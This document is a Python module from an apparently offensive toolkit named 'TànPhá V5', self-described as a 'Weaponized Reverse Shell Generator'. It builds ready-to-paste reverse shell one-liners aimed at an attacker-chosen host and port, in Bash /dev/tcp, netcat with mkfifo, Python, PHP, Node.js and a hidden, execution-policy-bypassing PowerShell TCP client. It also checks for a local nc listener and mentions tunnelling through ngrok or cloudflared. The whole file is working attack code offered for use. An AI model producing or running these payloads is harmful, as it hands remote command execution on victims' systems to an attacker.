#!/usr/bin/env python3
"""TànPhá V5 — Weaponized Reverse Shell Generator.

Generates various reverse shell payloads for Linux and Windows.
Designed to be used alongside a listener (nc, rlwrap) and a tunnel
(cloudflared, ngrok, serveo).

Author: Exelumare
"""
import os
import socket
import subprocess
import time

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus


class ReverseShellModule(BaseModule):
    name = "ReverseShell"
    module_id = "rev_shell"
    version = "1.0 (Payload Generator)"
    vulnerability_class = "COMMAND_INJECTION"
    default_impact = "SYSTEM_SHELL"
    default_privilege = "USER"

    def __init__(self, lhost=None, lport=None):
        super().__init__()
        self.lhost = lhost
        self.lport = lport

    def can_run(self, context: TargetContext) -> bool:
        # Modul ini nggak butuh target URL spesifik dari context, 
        # tapi butuh LHOST & LPORT yang di-set manual via CLI.
        return bool(self.lhost and self.lport)

    def _check_listener(self) -> bool:
        """Cek apakah listener lokal nyala di port yang diminta."""
        if not self.lport:
            return False
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1)
        try:
            # Nyoba connect ke localhost di port yang sama (simulasi)
            # Ini cuma ngecek apakah port-nya available (belum dipake listener)
            result = s.connect_ex(('127.0.0.1', int(self.lport)))
            s.close()
            # Kalau result == 0, artinya ada yang listen (nc jalan)
            return result == 0
        except Exception:
            return False

    def assess(self, context: TargetContext, scope_checker=None):
        print("=== TànPhá Reverse Shell Generator ===")
        if not self.lhost or not self.lport:
            print("[-] Missing LHOST or LPORT. Use --lhost <ip> --lport <port>")
            return []

        text = f"Reverse Shell payloads generated for {self.lhost}:{self.lport}"
        print(f"[*] {text}")
        
        return [Evidence(
            attempt_id="rev_shell_gen",
            module_id=self.module_id,
            module_version=self.version,
            location="N/A",
            parameter="N/A",
            outcome="PAYLOAD_GENERATED",
            reason_code="REV_SHELL_GEN",
            reason_detail=text,
            confidence=1.0,
            evidence_text=text,
            assess_payload="",
            baseline_reference="",
        )]

    def verify(self, context: TargetContext, evidence: Evidence, scope_checker=None):
        # Verifikasi bahwa listener lokal sudah jalan
        print(f"[*] Checking local listener on port {self.lport}...")
        if self._check_listener():
            print(f"[+] Listener detected on port {self.lport}.")
            return VerificationResult(
                status=VerificationStatus.VALIDATED,
                confidence=1.0,
                reason_code="LISTENER_READY",
                reason_detail=f"Local listener active on port {self.lport}",
                verify_payload="",
            )
        else:
            print(f"[-] No listener detected on port {self.lport}.")
            print(f"[*] Start it manually: nc -lvnp {self.lport}")
            return VerificationResult(
                status=VerificationStatus.INCONCLUSIVE,
                confidence=0.5,
                reason_code="LISTENER_NOT_FOUND",
                reason_detail=f"No listener on port {self.lport}",
                verify_payload="",
            )

    def exploit(self, context: TargetContext, finding: Finding):
        ip = self.lhost
        port = self.lport

        print("\n" + "="*60)
        print(f"   REVERSE SHELL PAYLOADS ({ip}:{port})")
        print("="*60 + "\n")

        payloads = {
            "Bash (TCP)": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "Bash (196)": f"0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196",
            "Netcat (OpenBSD)": f"nc -e /bin/sh {ip} {port}",
            "Netcat (Traditional)": f"rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {ip} {port} > /tmp/f",
            "Python 3": f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
            "PHP": f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "Node.js": f"require('child_process').exec('nc -e /bin/sh {ip} {port}')",
            "PowerShell (Windows)": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{ip}\",{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()",
        }

        for name, payload in payloads.items():
            print(f"[+] {name}:\n    {payload}\n")

        print("="*60)
        print("[*] Don't forget to start your listener first:")
        print(f"    nc -lvnp {port}")
        print("="*60 + "\n")

        return payloads
